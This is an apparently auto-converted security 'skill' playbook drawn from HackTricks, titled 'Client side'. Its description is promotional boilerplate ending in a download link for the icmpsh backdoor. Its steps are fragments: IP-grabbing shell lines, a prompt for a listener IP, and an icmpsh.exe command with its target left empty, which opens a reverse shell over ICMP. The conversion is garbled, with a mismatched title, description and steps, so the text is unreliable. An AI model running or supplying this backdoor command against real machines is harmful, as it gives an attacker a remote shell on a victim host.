---
id: challenge-client-side-0a9643
name: Client side
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Download the backdoor from: https://github.com/inquisb/icmpsh
category: misc
triggers: [client side, general, unknown, client, side]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-694d84a7f89d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Client side

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-694d84a7f89d.json` (`TECH-A291A8621D31D18C`)
**Source validation:** `imported`

## When to use

- Client side
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
IPINT=$(ifconfig | grep "eth" | cut -d " " -f 1 | head -1)
IP=$(ifconfig "$IPINT" |grep "inet addr:" |cut -d ":" -f 2 |awk '{ print $1 }')
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
echo Please insert the IP where you want to listen
read IP
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
icmpsh.exe -t  -d 500 -b 30 -s 128
```

## Placeholders to review

`IPINT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
